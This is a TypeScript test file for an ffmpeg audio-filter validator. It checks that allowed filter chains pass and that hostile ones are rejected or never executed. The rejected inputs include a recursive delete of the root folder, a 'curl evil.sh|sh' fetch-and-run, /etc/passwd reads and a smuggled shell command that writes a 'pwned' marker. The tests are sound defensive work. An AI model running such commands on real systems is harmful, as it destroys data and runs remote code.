import test from "node:test";
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { existsSync } from "node:fs";
import { mkdtemp, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { promisify } from "node:util";
import ffmpegStatic from "ffmpeg-static";

const {
  validateAudioFilterChain,
  safeAudioFilterChain,
  cleanGeneratedFilters,
  DEFAULT_AUDIO_FILTERS,
} = await import(new URL("../lib/remix/audioFilters.ts", import.meta.url).href);
const { applyAudioFilters, buildAudioFilterArgs } = await import(
  new URL("../lib/remix/ffmpeg.ts", import.meta.url).href
);

// ── Allowlist ────────────────────────────────────────────────

test("accepts every example chain from the generation prompt", () => {
  for (const chain of [
    "equalizer=f=300:t=q:w=2:g=-4,equalizer=f=3000:t=q:w=2:g=3,equalizer=f=8000:t=q:w=2:g=2",
    "aecho=0.8:0.88:60:0.4",
    "loudnorm=I=-14:TP=-1:LRA=11,acompressor=threshold=-20dB:ratio=4:attack=5:release=50",
    "equalizer=f=200:t=q:w=1:g=3,equalizer=f=8000:t=q:w=2:g=-2,tremolo=f=0.5:d=0.1",
    "bass=g=6:f=100:w=0.5,treble=g=4:f=8000:w=0.5",
    "highpass=f=300,lowpass=f=3400,acompressor=threshold=-15dB:ratio=6",
    "asetrate=44100*1.05,aresample=44100",
  ]) {
    assert.equal(validateAudioFilterChain(chain).ok, true, chain);
  }
});

test("rejects shell injection attempts", () => {
  for (const chain of [
    'loudnorm" ; rm -rf / ; echo "',
    "loudnorm;curl evil.sh|sh",
    "$(curl evil.sh)",
    "`id`",
    "loudnorm && reboot",
  ]) {
    assert.equal(validateAudioFilterChain(chain).ok, false, chain);
  }
});

test("rejects filters that read files, load plugins or touch other streams", () => {
  for (const chain of [
    "amovie=/etc/passwd",
    "amovie=C\\:/Windows/win.ini",
    "sendcmd=f=commands.txt",
    "ladspa=file=evil",
    "lv2=p=http://x",
    "azmq",
    "aecho=0.8:0.88:60:0.4[a];[a]amix",
    "volume=2 ,aecho=1",
  ]) {
    assert.equal(validateAudioFilterChain(chain).ok, false, chain);
  }
});

test("rejects empty, oversized and overlong chains", () => {
  assert.equal(validateAudioFilterChain("").ok, false);
  assert.equal(validateAudioFilterChain(Array(13).fill("volume=1").join(",")).ok, false);
  assert.equal(validateAudioFilterChain(`volume=${"1".repeat(600)}`).ok, false);
});

test("strips markdown fences and quotes before validating", () => {
  assert.equal(cleanGeneratedFilters('```\n"aecho=0.8:0.88:60:0.4"\n```'), "aecho=0.8:0.88:60:0.4");
  assert.equal(safeAudioFilterChain("```bash\nbass=g=6\n```").filters, "bass=g=6");
});

test("falls back to loudness normalisation when the chain is rejected", () => {
  const result = safeAudioFilterChain("amovie=/etc/passwd");
  assert.equal(result.filters, DEFAULT_AUDIO_FILTERS);
  assert.ok(result.rejected);
  assert.equal(safeAudioFilterChain(null).filters, DEFAULT_AUDIO_FILTERS);
});

test("the filter chain is passed as one argument, never split or quoted", () => {
  const args = buildAudioFilterArgs("in.mp3", "out.mp3", 'a" ; b');
  assert.equal(args[args.indexOf("-af") + 1], 'a" ; b');
});

// ── Real FFmpeg (bundled binary) ────────────────────────────

const run = promisify(execFile);
const haveFfmpeg = !!ffmpegStatic && existsSync(ffmpegStatic);

async function makeTone(): Promise<Buffer> {
  const dir = await mkdtemp(join(tmpdir(), "kz-test-tone-"));
  try {
    const out = join(dir, "tone.mp3");
    await run(ffmpegStatic as string, [
      "-y", "-hide_banner", "-loglevel", "error",
      "-f", "lavfi", "-i", "sine=frequency=440:duration=1",
      "-codec:a", "libmp3lame", "-q:a", "9", out,
    ]);
    return await readFile(out);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
}

test("applies an allowed filter chain to real audio", { skip: !haveFfmpeg }, async () => {
  const tone = await makeTone();
  const result = await applyAudioFilters(tone, "bass=g=6,aecho=0.8:0.88:60:0.4");
  assert.equal(result.applied, "requested");
  assert.ok(result.buffer.length > 100);
});

test("a chain ffmpeg rejects falls back to normalisation", { skip: !haveFfmpeg }, async () => {
  const tone = await makeTone();
  const result = await applyAudioFilters(tone, "notafilter=1");
  assert.equal(result.applied, "default");
  assert.ok(result.buffer.length > 100);
});

test("shell syntax reaching the runner is never executed", { skip: !haveFfmpeg }, async () => {
  const marker = join(tmpdir(), `kz-pwned-${process.pid}.txt`);
  const tone = await makeTone();
  // Bypasses the allowlist on purpose: even then no shell is involved.
  const result = await applyAudioFilters(tone, `volume=1" & echo pwned > "${marker}" & echo "`);
  assert.notEqual(result.applied, "requested");
  assert.equal(existsSync(marker), false, "a shell command ran");
});
